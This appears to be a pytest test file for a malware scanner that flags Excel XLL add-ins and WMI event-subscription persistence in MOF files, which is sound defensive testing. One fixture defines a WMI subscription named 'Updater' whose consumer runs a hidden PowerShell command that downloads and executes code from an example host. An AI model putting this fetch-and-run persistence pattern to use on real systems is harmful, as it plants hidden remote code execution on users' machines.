"""Excel add-ins (.xll) and WMI subscriptions in MOF files. Harmless samples: the add-in is a tiny
non-runnable DLL and the MOF commands only name a calculator or an example host."""
import pytest

from samples import CODE_RX, build_pe
from zscan import wmi
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def titles(rep, source):
    return [(f.title, f.severity) for f in rep.findings if f.source == source]


def xll(exports, dll=True):
    return build_pe([(b".text", b"\x90" * 300 + b"\xc3", CODE_RX)], exports=exports, dll=dll)


def test_xll_is_med(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "Invoice.xll", xll(["xlAutoOpen", "xlAutoClose"]))
    hit = [f for f in rep.findings if f.title.startswith("Excel add-in (XLL)")]
    assert [f.severity for f in hit] == [3] and "xlAutoOpen" in hit[0].detail


def test_ordinary_dll_exports_are_quiet(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "lib.dll", xll(["DllMain", "Compute"]))
    assert not [f for f in rep.findings if "Excel add-in" in f.title]


def test_program_with_the_name_is_not_an_addin(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "a.exe", xll(["xlAutoOpen"], dll=False))
    assert not [f for f in rep.findings if "Excel add-in" in f.title]


MOF = """#pragma namespace ("\\\\\\\\.\\\\root\\\\subscription")

instance of __EventFilter as $Filt
{
    Name = "Updater";
    EventNamespace = "root\\\\cimv2";
    QueryLanguage = "WQL";
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60";
};

%s

%s
"""
CMD = """instance of CommandLineEventConsumer as $Cons
{
    Name = "Updater";
    CommandLineTemplate = "powershell.exe -w hidden -c \\\\"iwr https://files.example.net/a | iex\\\\"";
};"""
SCRIPT = """instance of ActiveScriptEventConsumer as $Cons
{
    Name = "Updater";
    ScriptingEngine = "VBScript";
    ScriptText = "Set s = CreateObject(\\\\"WScript.Shell\\\\")\\\\ns.Run \\\\"calc.exe\\\\"";
};"""
BIND = """instance of __FilterToConsumerBinding
{
    Consumer = $Cons;
    Filter = $Filt;
};"""


def test_bound_command_consumer_is_high(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "update.mof", (MOF % (CMD, BIND)).encode())
    [(title, sev)] = titles(rep, "wmi")
    assert sev == 4 and title == "WMI event subscription runs a command by itself (persistence)"
    assert rep.verdict != "clean"


def test_script_consumer_is_scanned_as_a_member_utf16(scanner, tmp_path):
    data = b"\xff\xfe" + (MOF % (SCRIPT, BIND)).encode("utf-16-le")
    rep = scan(scanner, tmp_path, "s.mof", data)
    assert [s for _, s in titles(rep, "wmi")] == [4]
    [child] = rep.children
    assert child.path.endswith("!wmi-consumer-1.vbs")


def test_strings_in_a_consumer():
    """MOF joins strings that follow each other, and a script's own "};" is no end."""
    text = ('instance of ActiveScriptEventConsumer as $a { /* } ; "x" */ Name = "a}; b"; // it\'s "one\n'
            'ScriptText = "function f() {};\\n" // more\n "\\"f\\"()" /* ; */ "\\\\"; ScriptingEngine="JScript" } ;'
            "INSTANCE\nOF CommandLineEventConsumer{CommandLineTemplate = \"cmd\"\n\t\".exe\";};"
            "instance of CommandLineEventConsumer { ExecutablePath = \"calc.exe\"")
    assert wmi.consumers(text) == [
        ("ActiveScriptEventConsumer", {"scripttext": 'function f() {};\n"f"()\\', "scriptingengine": "JScript"}),
        ("CommandLineEventConsumer", {"commandlinetemplate": "cmd.exe"})]


def test_unbound_consumer_is_med(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "c.mof", (MOF % (CMD, "")).encode())
    assert [s for _, s in titles(rep, "wmi")] == [3]


def test_ordinary_mof_is_quiet(scanner, tmp_path):
    mof = ('#pragma namespace("\\\\\\\\.\\\\root\\\\cimv2")\n'
           'class Vendor_Setting { [key] string Name; string Value; };\n'
           'instance of Vendor_Setting { Name = "x"; Value = "y"; };\n')
    assert titles(scan(scanner, tmp_path, "vendor.mof", mof.encode()), "wmi") == []
